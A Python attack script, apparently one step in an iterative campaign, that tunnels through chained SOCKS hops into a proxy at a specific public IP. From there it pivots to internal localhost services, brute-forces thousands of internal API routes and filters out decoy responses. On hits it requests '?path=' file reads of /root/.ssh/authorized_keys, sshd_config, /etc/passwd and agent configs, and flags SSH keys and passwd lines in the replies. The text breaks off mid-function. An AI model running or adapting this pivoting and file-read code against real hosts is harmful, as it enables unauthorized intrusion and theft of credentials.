#!/usr/bin/env python3
"""Intent 9913 (resume of 9873/9852/9800/9834): route-surface adjudication on the B
namespace listener (124.64.9.117:8888 -> CONNECT 127.0.0.1:25526 abs-form ->
20002 / 20001) on the RESIDUAL queue left by run 51737583642.

What is new versus route_probe_9732.py (fact #9813):
  * RESIDUAL QUEUE: the previous run drained q20002 idx 0..859 and q20001
    idx 0..330 of the canonical queue (6,411 each).  This run starts from the
    residual (q20002 idx 860..6410 = 5,551; q20001 idx 331..6410 = 6,080) and
    REORDERS it so that "/release-54" anchor paths come FIRST, then the rest of
    the original residual order.  The original canonical index is carried in
    the log field "oi" for traceability.
  * SYNTHETIC FINGERPRINT FILTER: run 51737583642 showed every hit_candidate
    was a replayed synthetic template.  Known fingerprints (from fact #9813):
       - 4204B  sha8 9a295194231f  (POST origin 20002, 115 paths, stok
         ebcef7192af3, "Version":"1.0.36")
       - 9 small templates that confirmed reproducibly:
         20/2b37b043f172, 44/068bb3aa6a1e, 2408/2f21b474dd20,
         378/f62784936b14, 1156/68970042ace1, 2642/589c3d3ece9f,
         970/c9d190057970, 6185/a1dfa98c70b5, 21/f2b2e6b198a4
       - extra small hit_candidate templates: 39/4fa0397134a3,
         561/376ebb9b8fba, 459/ef54d48bdb3b, 20 seen across 2 paths,
         45/06b445ee38fb, 60/5dbeee2d1357
       - 151..176 KB random vendor HTML ("<!DOCTYPE html>" body, len>=40000,
         Server header random per response)
       - /etc/passwd 79B identical body sha8 6c94a884491e
         ("root:x:0:0:root:/root:/usr/bin/zsh\\nadmin:x:1000:1000:admin:...")
    A 200 body that matches any fingerprint (by (len,sha8) or by shape) is
    classified "synth_fp" instead of hit_candidate, and never triggers the
    confirm/followup path.  Only "clean" hits reach confirm.
  * The baseline differential oracle, relaxed window gate, pre-send pipelining
    and state checkpointing are inherited unchanged from route_probe_9732.py.
  * INTENT 10127 (followup hardening, facts 9978/10125):
      - do_followups wraps EVERY request in its own try/except, counts
        followup_miss / followup_exc and logs them (no silent return), retries
        once on the same socket, then falls back to FOLLOWUP_FALLBACK_BASES
        (/api/file_storage/load, /api/readfile) after a socket reconnect.
      - followup_clean is incremented ONLY when a followup request actually
        produced a response (fired > 0).
      - confirm: when r2 is None/exception, the socket is closed, re-opened
        via _reconnect_socket() and the confirm request is retried once.
      - DECISION: the 3448B (3448, "3c065523db11") synthetic fingerprint that
        a19ca5b registered is REWOUND in this branch only (set FP_3448=1 to
        restore the 9913 behaviour).  That registration suppressed the only
        two clean hits (/pai/login oi 2259, /sync/login oi 3057) so they could
        never reach confirm/followup; rewinding lets them be re-classified as
        hit_candidate so the ?path= followup responses can adjudicate whether
        the 3448B body is a path-dependent real route or a replayed template.
"""
import base64
import gzip
import hashlib
import json
import os
import random
import socket
import struct
import threading
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
AUTH = base64.b64encode(b"user:pass").decode()

# Runner hop set (9 proven hops from intent 9237) + the 35-hop live pool that
# answered 200 locally in intent 9704 (deduped, order preserved).
PRIMARY_HOPS = ["8.130.90.177:999", "47.91.29.151:8585", "47.116.126.57:1080",
                "139.224.195.153:8000", "39.102.213.50:9080", "8.148.24.225:4000",
                "121.43.154.123:80", "47.238.134.126:9098", "8.130.54.67:3129"]
EXTRA_HOPS = [
    "45.61.188.134:44499", "13.208.246.143:35158", "13.208.246.143:40264",
    "13.209.65.136:5958", "13.209.65.136:20080", "15.223.187.219:51537",
    "16.26.208.68:32804", "16.51.53.116:32753", "13.239.253.213:20000",
    "13.245.183.150:8182", "18.144.86.139:23407", "18.222.231.188:13523",
    "18.222.231.188:27161", "18.157.159.247:17933", "18.224.94.46:1080",
    "3.26.199.107:11594", "35.43.85.195:14078", "18.230.23.72:47688",
    "35.43.85.195:13217", "43.202.114.177:9002", "34.229.190.39:49868",
    "40.192.70.191:27909", "78.14.19.3:34852", "56.112.93.245:19050",
    "63.180.203.233:3128", "51.16.4.39:4097", "51.16.4.39:8595",
    "51.94.221.175:649",
]
HOPS = list(dict.fromkeys(PRIMARY_HOPS + EXTRA_HOPS))

BASE_NONCE = "I9913_" + str(int(time.time()))
DEADLINE = time.time() + float(os.environ.get("DEADLINE_S", "1200"))
T0 = time.time()
OUT = HERE / "route_probe_9913_results.jsonl"
STATE_PATH = HERE / "state_9913.json"
LOCK = threading.Lock()
COUNTS = {
    "win_attempts": 0, "connect_200": 0, "connect_non200": 0, "no_head": 0,
    "hollow39": 0, "http_resp": 0, "windows": 0, "drains": 0, "req": 0,
    "notfound": 0, "hollow": 0, "synthetic_eq": 0, "hit_candidate": 0,
    "hit_confirmed": 0, "anchor_release54": 0, "timeout": 0, "other": 0,
    "baseline_req": 0, "followup": 0,
    # intent 9800 additions
    "synth_fp": 0, "hit_clean": 0, "hit_clean_confirmed": 0,
    "anchor_req": 0, "anchor_clean": 0, "followup_clean": 0,
    # intent 10127 followup / confirm hardening counters
    "followup_miss": 0, "followup_exc": 0, "followup_fallback": 0,
    "confirm_miss": 0, "confirm_exc": 0, "reconnect": 0, "reconnect_fail": 0,
}

# ---------------------------------------------------------------------------
# Synthetic fingerprint filter (fact #9813, run 51737583642).
# Every hit_candidate in the previous run was a replayed synthetic template:
#   * 4204B sha8 9a295194231f  (POST origin 20002, 115 paths, stok ebcef7192af3)
#   * 9 small templates that confirmed reproducibly:
#       20/2b37b043f172 44/068bb3aa6a1e 2408/2f21b474dd20 378/f62784936b14
#       1156/68970042ace1 2642/589c3d3ece9f 970/c9d190057970
#       6185/a1dfa98c70b5 21/f2b2e6b198a4
#   * further small hit_candidate templates: 39/4fa0397134a3 561/376ebb9b8fba
#       459/ef54d48bdb3b 45/06b445ee38fb 60/5dbeee2d1357
#   * 151..176KB random vendor HTML (also 42KB/82KB), DOCTYPE html body
#   * /etc/passwd 79B identical body sha8 6c94a884491e
# ---------------------------------------------------------------------------
SYNTH_LEN_SHA = {
    (4204, "9a295194231f"), (20, "2b37b043f172"), (44, "068bb3aa6a1e"),
    (2408, "2f21b474dd20"), (378, "f62784936b14"), (1156, "68970042ace1"),
    (2642, "589c3d3ece9f"), (970, "c9d190057970"), (6185, "a1dfa98c70b5"),
    (21, "f2b2e6b198a4"), (39, "4fa0397134a3"), (561, "376ebb9b8fba"),
    (459, "ef54d48bdb3b"), (45, "06b445ee38fb"), (60, "5dbeee2d1357"),
    (79, "6c94a884491e"), (20, "2b37b043f172"),
    (23, "e2ad795d7c02"),
    (3448, "3c065523db11"),
}
# INTENT 10127 DECISION (fact 10125): a19ca5b registered the 3448B body
# sha8 3c065523db11 as a synthetic fingerprint, which suppressed the only two
# clean hits (/pai/login oi 2259, /sync/login oi 3057) so they never reached
# confirm/followup.  In THIS branch (i9979/repo) the fingerprint is REWOUND by
# default so that a 3448B body is classified hit_candidate again and the
# ?path= followup responses can decide whether it is a real path-dependent
# route or a replayed synthetic template.  Set FP_3448=1 to restore 9913.
if os.environ.get("FP_3448", "0") != "1":
    SYNTH_LEN_SHA.discard((3448, "3c065523db11"))
SYNTH_SHA = {s for _, s in SYNTH_LEN_SHA}
SYNTH_VENDOR_MIN = 40000

# Residual queue cursor left by run 51737583642 (fact #9813).
RESIDUAL_START = {
    "20002": int(os.environ.get("START_20002", "860")),
    "20001": int(os.environ.get("START_20001", "331")),
}
STOP = threading.Event()
STATE_EVERY_S = float(os.environ.get("STATE_EVERY_S", "15"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "8"))
RESP_TIMEOUT = float(os.environ.get("RESP_TIMEOUT", "6"))
BURST_K = int(os.environ.get("BURST_K", "8"))
STAGGER_MS = float(os.environ.get("STAGGER_MS", "5"))
BASELINE_EVERY = int(os.environ.get("BASELINE_EVERY", "40"))
MAX_BODY = int(os.environ.get("MAX_BODY", "600000"))
USE_EXTRA_HOPS = os.environ.get("USE_EXTRA_HOPS", "1") == "1"

AGENT_JSON_PATHS = [
    "/ipaas/airship/tools/argus/config/agent.json",
    "/vcache/data/unknown/tools/argus/config/agent.json",
    "/root/.ssh/authorized_keys",
    "/etc/ssh/sshd_config",
    "/etc/passwd",
]
# INTENT 10127: fallback route bases re-fired when the followup request does
# not answer on the original base after one same-socket retry.
FOLLOWUP_FALLBACK_BASES = [
    "/api/file_storage/load",
    "/api/readfile",
]

# High-value route bases (pprof-derived families: file_storage / readfile /
# GetProfileInfo / AgentServer / plugin manager / profile release-54 anchors).
BASE_ROUTES = [
    # file_storage family
    "/api/file_storage", "/api/file_storage/load", "/api/file_storage/get",
    "/api/file_storage/read", "/api/file_storage/list", "/api/file_storage/download",
    "/api/file_storage/info", "/api/filestorage", "/api/filestorage/load",
    "/api/filestorage/get", "/api/FileStorage", "/api/FileStorage/Load",
    "/api/FileStorage.Load", "/api/fileStorage", "/api/fileStorage/load",
    "/api/v1/file_storage", "/api/v1/file_storage/load", "/api/v2/file_storage",
    "/api/fs/read", "/api/fs/list", "/api/fs/get",
    # readfile family
    "/api/readfile", "/api/ReadFile", "/api/read_file", "/api/readfile/get",
    "/api/readfile/load", "/api/file/readfile", "/api/read", "/api/load",
    "/api/readfile.json", "/api/v1/readfile", "/api/v2/readfile",
    # GetProfileInfo family
    "/api/GetProfileInfo", "/api/getprofileinfo", "/api/get_profile_info",
    "/api/profile/info", "/api/profile/getinfo", "/api/profile/GetProfileInfo",
    "/api/profile/load", "/api/profile/read", "/api/profile/list",
    "/api/v1/profile", "/api/v1/profile/get", "/api/v2/profile", "/api/profile",
    # AgentServer family (pprof: pai-collect5/agent/server.(*AgentServer).Run)
    "/api/AgentServer", "/api/AgentServer/run", "/api/AgentServer/start",
    "/api/AgentServer/info", "/api/AgentServer/status", "/api/AgentServer/config",
    "/api/AgentServer/log", "/api/agentserver", "/api/agent_server",
    "/api/agent/server", "/api/server/agents", "/api/server/status",
    "/api/server/start", "/api/agent/info", "/api/agent/config",
    # plugin manager family (pprof: manager.(*pluginManager), PluginSynchronizer)
    "/api/plugin/load", "/api/plugin/loadbyprofile", "/api/plugin/sync",
    "/api/plugin/get", "/api/plugin/info", "/api/PluginManager/LoadByProfile",
    "/api/PluginManager/Load", "/api/PluginManager", "/api/pluginmanager/loadbyprofile",
    "/api/v1/plugin/load", "/plugin/load", "/api/plugin/lua",
    # profile release-54 anchors
    "/api/profile/release-54", "/api/profile/release-54/file_storage",
    "/api/profile/release-54/readfile", "/api/profile/release-54/plugin",
    "/api/profile/release-54/plugin/load", "/api/profile/release-54/config",
    "/api/profile/release-54/agent", "/api/profile/release-54/file",
    "/api/profile/release-54/file/read", "/api/profile/release-54/GetProfileInfo",
    # generic file / storage / config
    "/api/storage", "/api/storage/load", "/api/storage/read",
    "/api/fs", "/api/file", "/api/files", "/api/file/get", "/api/file/read",
    "/api/file/download", "/api/files/read", "/api/files/download",
    "/api/config", "/api/settings", "/api/agent/config", "/api/agent/profile",
    "/api/machine", "/api/machineid", "/api/node", "/api/tasks", "/api/events",
    "/api/dump", "/api/raw", "/api/snapshot", "/api/exec",
    "/file_storage", "/file_storage/load", "/readfile", "/getfile",
    "/GetProfileInfo", "/profile/get", "/plugin/load", "/file/read",
    "/ipaas/airship/tools/argus/config/agent.json",
]

QUERY_TEMPLATES = ["%s?path=%s", "%s?file=%s", "%s?name=%s", "%s?filename=%s",
                   "%s?profile=%s"]
PARAM_VALUES = AGENT_JSON_PATHS[:2] + ["release-54"]

OUTF = None


def sha8(b):
    try:
        return hashlib.sha256(b).hexdigest()[:12]
    except Exception:
        return ""


def log(obj):
    o = dict(obj)
    o["t"] = round(time.time() - T0, 1)
    s = json.dumps(o, ensure_ascii=False)
    print("R9913 " + s, flush=True)
    with LOCK:
        if OUTF is not None:
            try:
                OUTF.write(s + "\n")
                OUTF.flush()
            except Exception:
                pass


def _count(k, n=1):
    with LOCK:
        COUNTS[k] = COUNTS.get(k, 0) + n


def save_state(state, tag="tick"):
    obj = {
        "nonce": BASE_NONCE, "tag": tag,
        "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "q20002_idx": state["20002"]["idx"],
        "q20001_idx": state["20001"]["idx"],
        "q20002_len": len(state["20002"]["items"]),
        "q20001_len": len(state["20001"]["items"]),
        "counts": dict(COUNTS),
        "t": round(time.time() - T0, 1),
    }
    s = json.dumps(obj, ensure_ascii=False)
    print("STATE_9913 " + s, flush=True)
    try:
        tmp = STATE_PATH.with_suffix(".tmp")
        tmp.write_text(s)
        tmp.replace(STATE_PATH)
    except Exception:
        pass


def recv_head(s, timeout, cap=65536):
    s.settimeout(timeout)
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and time.time() < end and len(buf) < cap:
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        buf += c
    return buf


def recvn(s, n, timeout):
    d = b""
    end = time.time() + timeout
    while len(d) < n and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(n - len(d))
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        d += c
    return d


def socks_open(hop, timeout=None):
    timeout = timeout or OUTER_TIMEOUT
    h, p = hop.rsplit(":", 1)
    s = socket.create_connection((h, int(p)), timeout=min(timeout, 6.0))
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    d = recvn(s, 2, timeout)
    if d != b"\x05\x00":
        raise OSError("greet %r" % d)
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
              struct.pack("!H", PROXY_PORT))
    d = recvn(s, 4, timeout)
    if len(d) < 4:
        raise OSError("srep short %r" % d)
    if d[1] != 0:
        raise OSError("srep %r" % d)
    if d[3] == 1:
        recvn(s, 6, timeout)
    elif d[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    elif d[3] == 4:
        recvn(s, 18, timeout)
    return s


def build_window_request(port, mode):
    """CONNECT header + the /api/profile request, sent in ONE write (pre-send)."""
    if mode == "origin":
        conn = ("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % (port, port)).encode()
        req = ("GET /api/profile HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
               "User-Agent: curl/8.0\r\nAccept: */*\r\n"
               "Connection: keep-alive\r\n\r\n" % port).encode()
    else:  # abs-form through 25526 goproxy
        conn = ("CONNECT 127.0.0.1:25526 HTTP/1.1\r\nHost: 127.0.0.1:25526\r\n"
                "Proxy-Authorization: Basic %s\r\n"
                "Proxy-Connection: keep-alive\r\n\r\n" % AUTH).encode()
        req = ("GET http://127.0.0.1:%d/api/profile HTTP/1.1\r\n"
               "Host: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
               "Accept: */*\r\nConnection: keep-alive\r\n\r\n"
               % (port, port)).encode()
    return conn + req


def _parse_head(head):
    hm = {}
    for l in head.split(b"\r\n")[1:]:
        if b":" in l:
            k, v = l.split(b":", 1)
            hm[k.strip().lower().decode("latin1", "replace")] = \
                v.strip().decode("latin1", "replace")
    first = head.split(b"\r\n")[0].decode("latin1", "replace")
    return first, hm


def read_one_http(s, buf, timeout):
    """Parse one HTTP response from buf + socket.  Body capped at MAX_BODY."""
    if b"\r\n\r\n" not in buf:
        buf += recv_head(s, timeout)
    if b"\r\n\r\n" not in buf:
        return None, buf
    head, sep, body = buf.partition(b"\r\n\r\n")
    first, hm = _parse_head(head)
    try:
        n = int(hm.get("content-length", "0") or 0)
    except Exception:
        n = 0
    want = n if n and n > 0 else MAX_BODY
    want = min(want, MAX_BODY)
    end = time.time() + timeout
    while len(body) < want and time.time() < end:
        try:
            s.settimeout(max(0.05, end - time.time()))
            c = s.recv(65536)
        except (socket.timeout, TimeoutError):
            break
        except Exception:
            break
        if not c:
            break
        body += c
    return {"status": first, "headers": hm,
            "body": body[:want] if n else body[:MAX_BODY],
            "declared": n}, b""


def is_synth_fp(r):
    """True if the 200 response matches a known synthetic template fingerprint."""
    if r is None:
        return False
    body = r.get("body") or b""
    n = len(body)
    s = sha8(body)
    if (n, s) in SYNTH_LEN_SHA or s in SYNTH_SHA:
        return True
    # 151..176 KB (and 42/82 KB) random vendor HTML: starts with DOCTYPE html
    if n >= SYNTH_VENDOR_MIN and body.lstrip()[:15].lower().startswith(b"<!doctype html"):
        return True
    return False


def classify(r, baseline):
    """Classify one HTTP response against baseline + the synthetic fingerprints."""
    if r is None:
        return "no_resp"
    st = r.get("status") or ""
    body = r.get("body") or b""
    if "404" in st and body.startswith(b"404 page not found"):
        return "404"
    if "200" in st and len(body) == 0:
        return "hollow"
    if "200" in st:
        if baseline and len(body) == baseline.get("blen", -1) and \
                sha8(body) == baseline.get("sha"):
            return "synthetic_baseline_eq"
        if is_synth_fp(r):
            return "synth_fp"
        return "hit_candidate"
    return "other"


def _hdr_summary(r):
    h = r.get("headers", {})
    keys = ("server", "content-type", "content-length", "composed-by",
            "x-request-id", "cf-ray", "etag", "last-modified", "date")
    out = {}
    for k in keys:
        v = h.get(k)
        if v is not None:
            out[k] = v[:120]
    return out


def request_origin(s, port, method, path):
    hdr = ("%s %s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\nUser-Agent: curl/8.0\r\n"
           "Accept: */*\r\nConnection: keep-alive\r\n"
           % (method, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def request_abs(s, port, method, path):
    hdr = ("%s http://127.0.0.1:%d%s HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n"
           "User-Agent: curl/8.0\r\nAccept: */*\r\nConnection: keep-alive\r\n"
           % (method, port, path, port)).encode()
    if method == "POST":
        hdr += b"Content-Type: application/json\r\nContent-Length: 2\r\n\r\n{}"
    else:
        hdr += b"\r\n"
    s.sendall(hdr)
    r, _ = read_one_http(s, b"", RESP_TIMEOUT)
    return r


def do_request(sock, port, mode, method, path):
    if mode == "abs":
        return request_abs(sock, port, method, path)
    return request_origin(sock, port, method, path)


def is_404(status, body):
    if "404" not in (status or ""):
        return False
    return (body or b"").startswith(b"404 page not found")


def _rand_path(tag):
    r = random.randrange(0, 1 << 40)
    return "/__i9732_%s_%s_%x__" % (tag, BASE_NONCE, r)


def take_baseline(sock, port, mode, tag="base"):
    """Request a random NON-EXISTENT path; returns the baseline record."""
    p = _rand_path(tag)
    r = do_request(sock, port, mode, "GET", p)
    _count("baseline_req")
    if r is None:
        return None, {"phase": "baseline", "path": p, "kind": "no_resp"}
    b = r.get("body") or b""
    rec = {"phase": "baseline", "path": p, "status": r.get("status"),
           "blen": len(b), "sha": sha8(b), "declared": r.get("declared"),
           "hdrs": _hdr_summary(r),
           "prefix": b[:160].decode("latin1", "replace").replace("\n", "\\n")}
    rec["kind"] = "baseline_404" if is_404(r.get("status"), b) else \
        ("baseline_hollow" if len(b) == 0 else "baseline_200")
    log(rec)
    if len(b) == 0 or is_404(r.get("status"), b):
        return None, rec
    return {"blen": len(b), "sha": sha8(b),
            "status": r.get("status")}, rec


def build_queues():
    """Two canonical queues: 20002 (origin+abs) and 20001 (abs), then take the
    RESIDUAL slice left by run 51737583642 and reorder it:
        release-54 anchor paths first, then the remaining residual order.
    Each item is (method, path, original_canonical_index)."""
    q2 = []
    q1 = []
    seen2 = set()
    seen1 = set()

    def add(q, seen, method, path):
        k = (method, path)
        if k in seen:
            return
        seen.add(k)
        q.append(k)

    for p in BASE_ROUTES:
        forms = [p] if p.endswith("/") else [p, p + "/"]
        for f in forms:
            for m in ("GET", "POST"):
                add(q2, seen2, m, f)
                add(q1, seen1, m, f)
    for base in ("/api/file_storage", "/api/file_storage/load", "/api/readfile",
                 "/api/readfile/get", "/api/file/read", "/api/file/get",
                 "/api/GetProfileInfo", "/api/profile/info", "/api/files/read",
                 "/api/AgentServer/config", "/api/plugin/load"):
        for tmpl in QUERY_TEMPLATES:
            for v in PARAM_VALUES:
                add(q2, seen2, "GET", tmpl % (base, v))
                add(q1, seen1, "GET", tmpl % (base, v))
    try:
        raw = gzip.decompress(base64.b64decode(
            (HERE / "extra34.b64").read_text()))
        paths = [l.strip() for l in raw.decode("utf-8", "replace").splitlines()
                 if l.strip()]
    except Exception as exc:
        log({"phase": "extra34_load_error", "err": repr(exc)})
        paths = []
    for p in paths:
        add(q2, seen2, "POST", p)
        add(q1, seen1, "GET", p)

    def residual(q, start):
        items = [(m, p, i) for i, (m, p) in enumerate(q) if i >= start]
        anchor = [t for t in items if "release-54" in t[1]]
        rest = [t for t in items if "release-54" not in t[1]]
        return anchor + rest, len(anchor)

    r2, a2 = residual(q2, RESIDUAL_START["20002"])
    r1, a1 = residual(q1, RESIDUAL_START["20001"])
    log({"phase": "queues_built", "q20002": len(q2), "q20001": len(q1),
         "extra34": len(paths), "highvalue": len(q2) - len(paths),
         "residual20002": len(r2), "residual20001": len(r1),
         "anchor20002": a2, "anchor20001": a1,
         "start": RESIDUAL_START})
    return {"20002": r2, "20001": r1}


def _take(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] >= len(q["items"]):
            return None, True
        i = q["idx"]
        q["idx"] += 1
        return q["items"][i], False


def _requeue(state, qname):
    with LOCK:
        q = state[qname]
        if q["idx"] > 0:
            q["idx"] -= 1


def _drain(wid, sock, kind, state, qname, first_resp):
    """Drain the queue on an open window socket with a baseline differential."""
    port = int(qname)
    _count("drains")
    base, base_rec = take_baseline(sock, port, kind, tag="b0")
    if base_rec.get("kind") == "no_resp":
        # socket already dead after the window response; nothing to drain
        try:
            sock.close()
        except Exception:
            pass
        return
    # classify the pipelined /api/profile response too
    if first_resp is not None:
        cls = classify(first_resp, base)
        _bump_class(cls)
        b = first_resp.get("body") or b""
        log({"phase": "first_response", "port": port, "mode": kind,
             "status": first_resp.get("status"), "blen": len(b), "sha8": sha8(b),
             "cls": cls, "anchor": b"release-54" in b,
             "hdrs": _hdr_summary(first_resp),
             "prefix": b[:200].decode("latin1", "replace").replace("\n", "\\n")})
        if b"release-54" in b:
            _count("anchor_release54")
    n_since_base = 0
    while not STOP.is_set() and time.time() < DEADLINE:
        task, done = _take(state, qname)
        if done or task is None:
            break
        method, path, oi = task
        anchor_req = "release-54" in path
        if anchor_req:
            _count("anchor_req")
        try:
            r = do_request(sock, port, kind, method, path)
        except Exception:
            _requeue(state, qname)
            _count("timeout")
            try:
                sock.close()
            except Exception:
                pass
            return
        if r is None:
            _requeue(state, qname)
            _count("timeout")
            try:
                sock.close()
            except Exception:
                pass
            return
        _count("req")
        b = r.get("body") or b""
        cls = classify(r, base)
        _bump_class(cls)
        anchor = b"release-54" in b
        if anchor:
            _count("anchor_release54")
        clean = (cls == "hit_candidate")
        if clean:
            _count("hit_clean")
        if clean and anchor_req:
            _count("anchor_clean")
        rec = {"phase": "resp", "port": port, "mode": kind, "m": method,
               "path": path[:200], "oi": oi, "status": r.get("status"),
               "blen": len(b), "sha8": sha8(b), "cls": cls, "anchor": anchor,
               "anchor_req": anchor_req, "clean": clean}
        if cls in ("hit_candidate", "synth_fp", "other"):
            rec["hdrs"] = _hdr_summary(r)
            rec["prefix"] = b[:240].decode("latin1", "replace").replace("\n", "\\n")
        log(rec)
        if clean or anchor:
            # confirm reproducibility: re-request the same path once.
            # INTENT 10127: on exception/None, close the socket, reconnect
            # via _reconnect_socket() and retry the confirm request once.
            r2 = None
            try:
                r2 = do_request(sock, port, kind, method, path)
            except Exception as exc:
                _count("confirm_exc")
                log({"phase": "confirm_exc", "port": port, "path": path[:200],
                     "oi": oi, "m": method,
                     "err": "%s: %s" % (type(exc).__name__, str(exc)[:120])})
                r2 = None
            if r2 is None:
                _count("confirm_miss")
                log({"phase": "confirm_miss", "port": port, "path": path[:200],
                     "oi": oi, "m": method})
                try:
                    sock.close()
                except Exception:
                    pass
                sock = _reconnect_socket(wid, port, kind)
                if sock is not None:
                    try:
                        r2 = do_request(sock, port, kind, method, path)
                    except Exception as exc:
                        _count("confirm_exc")
                        log({"phase": "confirm_exc", "port": port,
                             "path": path[:200], "oi": oi, "m": method,
                             "retry": 1,
                             "err": "%s: %s" % (type(exc).__name__,
                                                str(exc)[:120])})
                        r2 = None
                if r2 is None:
                    log({"phase": "confirm_giveup", "port": port,
                         "path": path[:200], "oi": oi, "m": method})
                    _count("timeout")
                    break
            if r2 is not None:
                b2 = r2.get("body") or b""
                same = (len(b2) == len(b) and sha8(b2) == sha8(b))
                _count("hit_confirmed" if same else "hit_candidate")
                if same and clean:
                    _count("hit_clean_confirmed")
                log({"phase": "confirm", "port": port, "path": path[:200],
                     "oi": oi, "m": method, "blen2": len(b2),
                     "sha8_2": sha8(b2), "same": same, "clean": clean,
                     "status2": r2.get("status"),
                     "prefix2": b2[:240].decode("latin1", "replace").replace("\n", "\\n")})
                if same:
                    sock, fired = do_followups(sock, port, kind, path, r2, wid)
                    if clean and fired > 0:
                        _count("followup_clean")
        n_since_base += 1
        if BASELINE_EVERY and n_since_base >= BASELINE_EVERY:
            nb, nrec = take_baseline(sock, port, kind, tag="br")
            n_since_base = 0
            if nb is not None:
                base = nb
            if nrec.get("kind") == "no_resp":
                break
    try:
        sock.close()
    except Exception:
        pass


def _bump_class(cls):
    if cls == "404":
        _count("notfound")
    elif cls == "hollow":
        _count("hollow")
    elif cls == "synthetic_baseline_eq":
        _count("synthetic_eq")
    elif cls == "synth_fp":
        _count("synth_fp")
    elif cls == "hit_candidate":
        _count("hit_candidate")
    elif cls == "other":
        _count("other")


def _reconnect_socket(wid, port, kind):
    """INTENT 10127: reopen the tunnel socket after close.

    wid is the value passed to _drain ("hop:<hop>" from hop_worker, or
    "direct").  Reuses open_window() so the CONNECT 200 header and the
    initial window response are consumed exactly as at drain start.
    Returns a live socket, or None (reconnect_fail counted)."""
    hop = None
    if isinstance(wid, str) and wid.startswith("hop:"):
        hop = wid[4:]
    try:
        s, rec, _first = open_window(port, kind, hop)
    except Exception as exc:
        _count("reconnect_fail")
        log({"phase": "reconnect", "port": port, "ok": False, "wid": wid,
             "err": "%s: %s" % (type(exc).__name__, str(exc)[:120])})
        return None
    if s is None:
        _count("reconnect_fail")
        log({"phase": "reconnect", "port": port, "ok": False, "wid": wid,
             "rec": {k: rec.get(k) for k in ("kind", "connect", "err",
                                              "head_len")}})
        return None
    _count("reconnect")
    log({"phase": "reconnect", "port": port, "ok": True, "wid": wid,
         "kind": rec.get("kind"), "status": rec.get("status"),
         "blen": rec.get("blen")})
    return s


def _followup_once(sock, port, kind, path):
    """Fire one followup request; returns (resp, exc_str)."""
    try:
        return do_request(sock, port, kind, "GET", path), None
    except Exception as exc:
        return None, "%s: %s" % (type(exc).__name__, str(exc)[:120])


def _log_followup(port, path, filled, r3, tag):
    b3 = r3.get("body") or b""
    log({"phase": "followup", "tag": tag, "port": port, "path": path[:240],
         "filled": filled, "status": r3.get("status"), "blen": len(b3),
         "sha8": sha8(b3),
         "machineid": b"MachineID" in b3, "agentjson": b"agent.json" in b3,
         "sshkey": b"ssh-ed25519" in b3 or b"ssh-rsa" in b3,
         "passwd": b"root:" in b3,
         "prefix": b3[:400].decode("latin1", "replace").replace("\n", "\\n")})


def do_followups(sock, port, kind, path, r2, wid=None):
    """On a hit candidate, try read-only file reads through the same route.

    INTENT 10127: every followup request is wrapped in its own try/except.
    A None response (followup_miss) or an exception (followup_exc) is both
    counted AND logged (no silent return).  Each miss is retried once on the
    same socket; if that still fails, the socket is closed, reconnected via
    _reconnect_socket() and the request is re-fired as
    FOLLOWUP_FALLBACK_BASES + '?path=<file>' (followup_fallback counted on
    success).

    Returns (sock, fired): sock is the (possibly reconnected) socket and
    fired is the number of followup responses actually received.  The caller
    increments followup_clean only when fired > 0."""
    base = path.split("?")[0].rstrip("/")
    fired = 0
    for pth in AGENT_JSON_PATHS:
        fpath = base + "?path=" + pth
        r3, exc = _followup_once(sock, port, kind, fpath)
        if exc is not None:
            _count("followup_exc")
            log({"phase": "followup_exc", "port": port, "path": fpath[:240],
                 "filled": pth, "try": 1, "err": exc})
        elif r3 is None:
            _count("followup_miss")
            log({"phase": "followup_miss", "port": port, "path": fpath[:240],
                 "filled": pth, "try": 1})
        if r3 is not None:
            _count("followup")
            fired += 1
            _log_followup(port, fpath, pth, r3, "followup")
            continue
        # retry once on the same socket
        r4, exc4 = _followup_once(sock, port, kind, fpath)
        if exc4 is not None:
            _count("followup_exc")
            log({"phase": "followup_exc", "port": port, "path": fpath[:240],
                 "filled": pth, "try": 2, "err": exc4})
        elif r4 is None:
            _count("followup_miss")
            log({"phase": "followup_miss", "port": port, "path": fpath[:240],
                 "filled": pth, "try": 2})
        if r4 is not None:
            _count("followup")
            fired += 1
            _log_followup(port, fpath, pth, r4, "followup_retry")
            continue
        # reconnect, then re-fire on the fallback route bases
        try:
            sock.close()
        except Exception:
            pass
        sock = _reconnect_socket(wid, port, kind)
        if sock is None:
            log({"phase": "followup_giveup", "port": port,
                 "path": fpath[:240], "filled": pth,
                 "reason": "reconnect_failed"})
            break
        for fb in FOLLOWUP_FALLBACK_BASES:
            fbpath = fb + "?path=" + pth
            r5, exc5 = _followup_once(sock, port, kind, fbpath)
            if exc5 is not None:
                _count("followup_exc")
                log({"phase": "followup_exc", "port": port,
                     "path": fbpath[:240], "filled": pth,
                     "try": "fallback", "err": exc5})
            elif r5 is None:
                _count("followup_miss")
                log({"phase": "followup_miss", "port": port,
                     "path": fbpath[:240], "filled": pth,
                     "try": "fallback"})
            else:
                _count("followup")
                _count("followup_fallback")
                fired += 1
